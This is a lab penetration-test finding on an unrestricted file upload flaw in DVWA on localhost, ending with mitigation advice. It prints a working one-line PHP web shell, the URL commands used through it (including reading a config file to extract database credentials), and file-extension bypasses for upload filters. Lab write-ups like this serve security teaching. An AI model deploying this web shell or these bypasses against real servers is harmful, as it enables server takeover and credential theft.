# Finding 04 — File Upload Vulnerability

<div align="center">

![Severity](https://img.shields.io/badge/Severity-Critical-critical?style=for-the-badge)
![OWASP](https://img.shields.io/badge/OWASP-A04%3A%20Insecure%20Design-red?style=for-the-badge)
![Status](https://img.shields.io/badge/Status-Exploited-darkred?style=for-the-badge)
![Tool](https://img.shields.io/badge/Tool-Browser%20%2B%20Burp-FF6633?style=for-the-badge)

</div>

---

## Vulnerability Summary

| Field              | Details                                                        |
| ------------------ | -------------------------------------------------------------- |
| **Vulnerability**  | Unrestricted File Upload → Remote Code Execution (RCE)         |
| **Location**       | `http://localhost:8080/dvwa/vulnerabilities/upload/`           |
| **Parameter**      | File upload form (multipart/form-data)                         |
| **Severity**       | 🔴 Critical                                                    |
| **OWASP Category** | A04:2021 — Insecure Design                                     |
| **CVSS Score**     | 9.8 (Critical)                                                 |
| **Impact**         | Remote Code Execution, full server takeover, data exfiltration |

---

## Description

A file upload vulnerability exists when an application allows users to upload files but fails to enforce what _type_ of file can be uploaded. At first glance, a file upload feature seems straightforward — but it becomes one of the most dangerous attack surfaces a web application can have when validation is absent or incorrectly implemented.

The attack chain has two distinct steps that together create a complete server compromise: first, **upload a malicious file** to the server; then, **access that file through the web server** to trigger its execution. The gap that makes this possible is the combination of an application that doesn't validate file content and a web server that will execute any script placed in a web-accessible directory.

The weapon of choice here is a **PHP web shell** — a tiny PHP file that accepts OS commands through a URL parameter and executes them on the server. Think of it as installing a remote control on the server through the front door.

---

## Exploitation

### Step 1 — Create the Web Shell

The simplest functional PHP web shell is a single line of code. This file was saved as `shell.php`:

```php
<?php
// This one-liner is all it takes — it reads the 'cmd' parameter from the URL
// and passes it directly to the system() function for OS execution.
if(isset($_GET['cmd'])) {
    system($_GET['cmd']);
}
?>
```

Once this file is uploaded and accessible, any OS command can be executed by visiting:

```
http://localhost:8080/dvwa/hackable/uploads/shell.php?cmd=whoami
```

### Step 2 — Upload the Web Shell

The DVWA upload form was used to submit `shell.php` directly. The application performed no validation whatsoever — no file type check, no extension check, no MIME type inspection. The server responded with a success message confirming the upload path:

```
../../hackable/uploads/shell.php successfully uploaded!
```

This path immediately tells us two things: where the file was stored, and that it is directly accessible through the browser.

### Step 3 — Achieve Remote Code Execution

With the web shell in place, full OS command execution is achieved through the browser URL. Each of the following commands was tested and confirmed:

```bash
# Confirm execution context — what user is the web server running as?
http://.../shell.php?cmd=id
→ uid=33(www-data) gid=33(www-data) groups=33(www-data)

# Identify the server environment
http://.../shell.php?cmd=uname -a
→ Linux dvwa-container 5.10.0 #1 SMP x86_64 GNU/Linux

# Traverse the server's directory structure
http://.../shell.php?cmd=ls /var/www
→ html  dvwa  config  uploads

# Extract database credentials from the DVWA config file
http://.../shell.php?cmd=cat /var/www/dvwa/config/config.inc.php
→ db_password = 'p@ssw0rd'
→ db_user = 'dvwa'
```

In a real penetration test, the next step from this position would be to use the RCE to establish a **reverse shell** — a persistent interactive terminal session back to the attacker's machine — escalating from a web shell to full interactive server access.

### Step 4 — Extension Bypass (Advanced)

For applications that _do_ check the file extension, the following bypass techniques were also tested:

```
shell.phtml      # PHP executes .phtml — missed by blocklists that only filter .php
shell.php5       # Another valid PHP execution extension
shell.php.jpg    # On misconfigured Apache servers, any .php in the filename triggers execution
```

The fact that multiple extensions trigger PHP execution on Apache demonstrates that a **blocklist approach is fundamentally flawed** — developers cannot anticipate every extension that the server might execute.

---

## 📸 Proof of Exploitation

![File Upload RCE](<file-upload(fu).jpeg>)
![File Upload RCE](fu1.jpeg)
![File Upload RCE](fu2.jpeg)
![File Upload RCE](fu3.jpeg)

_Left panel: `shell.php` successfully uploaded with no validation error. Right panel: RCE confirmed — OS commands including `id`, `whoami`, directory listing, and database credential extraction all executing through the browser URL._

---

## Mitigation

**Primary Fix — Allowlist File Types and Validate Content**

The correct approach is to define an explicit allowlist of permitted file types (e.g., only `.jpg`, `.png`, `.gif` for an image upload feature) and then validate that the uploaded file's _content_ actually matches one of those types — not just the filename extension, which an attacker controls. This means performing server-side MIME type detection by inspecting the file's magic bytes (the first few bytes of the file that identify its true format):

**Additional Hardening Measures**

Rename uploaded files to a randomly generated string (e.g., a UUID) on the server — this ensures that even if a malicious file is somehow uploaded, the attacker cannot predict its URL. Configure the web server to **never execute scripts** in the uploads directory by adding a server-level rule (e.g., an Apache `.htaccess` file that disables PHP execution in that path). Implement **file size limits** to prevent denial-of-service through disk exhaustion.

---

<div align="center">

_← [Previous: 03 — Command Injection](../03-command-injection/finding.md) &nbsp;|&nbsp; [Back to Index](../README.md) &nbsp;|&nbsp; [Next: 05 — Brute Force →](../05-brute-force/finding.md)_

</div>
